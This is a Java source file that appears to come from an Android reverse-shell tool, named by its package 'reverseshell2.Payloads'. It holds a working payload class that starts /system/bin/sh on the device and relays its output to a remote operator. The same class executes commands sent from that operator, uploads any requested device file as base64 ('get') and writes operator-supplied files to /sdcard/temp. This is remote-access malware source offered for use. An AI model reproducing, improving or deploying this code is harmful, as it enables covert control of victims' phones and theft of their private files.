package com.example.reverseshell2.Payloads;

import android.app.Activity;
import android.content.Context;
import android.util.Base64;
import android.util.Log;

import com.example.reverseshell2.proto;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;

/**
 * Interactive device shell, driven from the connection command loop.
 *
 * startShell() spawns /system/bin/sh plus one output-pump thread; every
 * frame the connection loop receives while the shell is active goes to
 * handleFrame(). When sh dies the pump sends the "Exiting" frame and the
 * shell deactivates, so the very next frame is again an interpreter
 * command -- no bytes are ever swallowed or misrouted.
 */
public class newShell {
    static String TAG = "newTAGClass";

    /** Mirrors the Python side: refuse transfers bigger than this. */
    static final long MAX_TRANSFER = 16L * 1000 * 1000;

    Context context;
    Activity activity;

    private Process process;
    private OutputStream shellIn;
    private volatile boolean active;

    public newShell(Activity activity, Context context) {
        this.context = context;
        this.activity = activity;
    }

    public boolean isActive() {
        return active;
    }

    public void startShell() throws IOException {
        proto.send("----------Starting Shell----------");
        process = new ProcessBuilder("system/bin/sh").redirectErrorStream(true).start();
        shellIn = process.getOutputStream();
        active = true;
        final InputStream processOut = process.getInputStream();
        Thread pump = new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    BufferedReader reader = new BufferedReader(new InputStreamReader(processOut));
                    StringBuilder chunk = new StringBuilder();
                    String line;
                    while ((line = reader.readLine()) != null) {
                        chunk.append(line).append("\n");
                        if (chunk.length() > 8192) {
                            proto.sendAsync(chunk.toString());
                            chunk.setLength(0);
                        }
                    }
                    if (chunk.length() > 0) {
                        proto.sendAsync(chunk.toString());
                    }
                } catch (IOException e) {
                    Log.d(TAG, "shell output pump: " + e);
                } finally {
                    proto.sendAsync("Exiting");
                    active = false;
                    destroy();
                }
            }
        }, "shell-pump");
        pump.setDaemon(true);
        pump.start();
    }

    public void destroy() {
        active = false;
        if (process != null) {
            process.destroy();
            process = null;
        }
    }

    /**
     * Route one incoming frame while the shell is active.
     * Returns false when the shell has ended.
     */
    public boolean handleFrame(String a) {
        if (!active) {
            return false;
        }
        try {
            if (a.startsWith("putFile")) {
                String[] data = a.split("<");
                if (data.length < 4) {
                    Log.d(TAG, "malformed putFile frame");
                    return true;
                }
                String filename = sanitize(data[1]);
                String fileext = sanitize(data[2]);
                String encodedString = data[3];
                setBase64Data(filename + "." + fileext, encodedString);
            } else if (a.startsWith("get ")) {
                sendFile(a.substring(4).trim());
            } else if (a.startsWith("put ")) {
                // operator requested an upload; the Python side sends the payload next
                proto.sendAsync("putFile");
            } else {
                shellIn.write((a + "\n").getBytes("UTF-8"));
                shellIn.flush();
            }
        } catch (IOException e) {
            Log.d(TAG, "shell frame handling: " + e);
            proto.sendAsync("Exiting");
            destroy();
            return false;
        }
        return active;
    }

    private void sendFile(String filepath) {
        File file = new File(filepath);
        if (!file.exists() || !file.isFile()) {
            Log.d(TAG, "notexists");
            proto.sendAsync("File Doesnt Exists");
            return;
        }
        if (file.length() > MAX_TRANSFER) {
            proto.sendAsync("Cant transfer Large File");
            return;  // do NOT follow up with a getFile frame and a null payload
        }
        String base64_data = getBase64Data(file);
        if (base64_data == null) {
            proto.sendAsync("Cant transfer Large File");
            return;
        }
        String full_filename = filepath.substring(filepath.lastIndexOf("/") + 1);
        String name, ext;
        int dot = full_filename.lastIndexOf('.');
        if (dot > 0) {
            name = sanitize(full_filename.substring(0, dot));
            ext = sanitize(full_filename.substring(dot + 1));
        } else {
            // names without a dot used to crash the split; carry them as .bin
            name = sanitize(full_filename);
            ext = "bin";
        }
        proto.sendAsync("getFile");
        proto.sendAsync(name + "|_|" + ext + "|_|" + base64_data);
    }

    private static String sanitize(String s) {
        return s.replaceAll("[^A-Za-z0-9._-]", "");
    }

    private String getBase64Data(File file) {
        if (file.length() > MAX_TRANSFER) {
            return null;  // check BEFORE allocating the byte array
        }
        byte[] getBytes = new byte[(int) file.length()];
        try {
            InputStream is = new FileInputStream(file);
            int got = 0;
            while (got < getBytes.length) {
                int n = is.read(getBytes, got, getBytes.length - got);
                if (n < 0) {
                    break;
                }
                got += n;
            }
            is.close();
        } catch (IOException e) {
            e.printStackTrace();
            return null;
        }
        try {
            return Base64.encodeToString(getBytes, Base64.DEFAULT);
        } catch (OutOfMemoryError e) {
            return null;
        }
    }

    private void setBase64Data(String filename, final String base64Data) {
        String myfolder = "/sdcard/temp";
        File f = new File(myfolder);
        if (!f.exists()) {
            f.mkdir();
        }
        final File file = new File(myfolder + "/" + filename);
        try {
            if (file.exists()) {
                file.delete();
            }
            file.createNewFile();
            FileOutputStream fos = new FileOutputStream(file);
            fos.write(Base64.decode(base64Data, Base64.NO_WRAP));
            fos.close();
        } catch (IOException e) {
            e.printStackTrace();
        } catch (IllegalArgumentException e) {
            Log.d(TAG, "bad base64 in putFile payload");
        }
    }
}
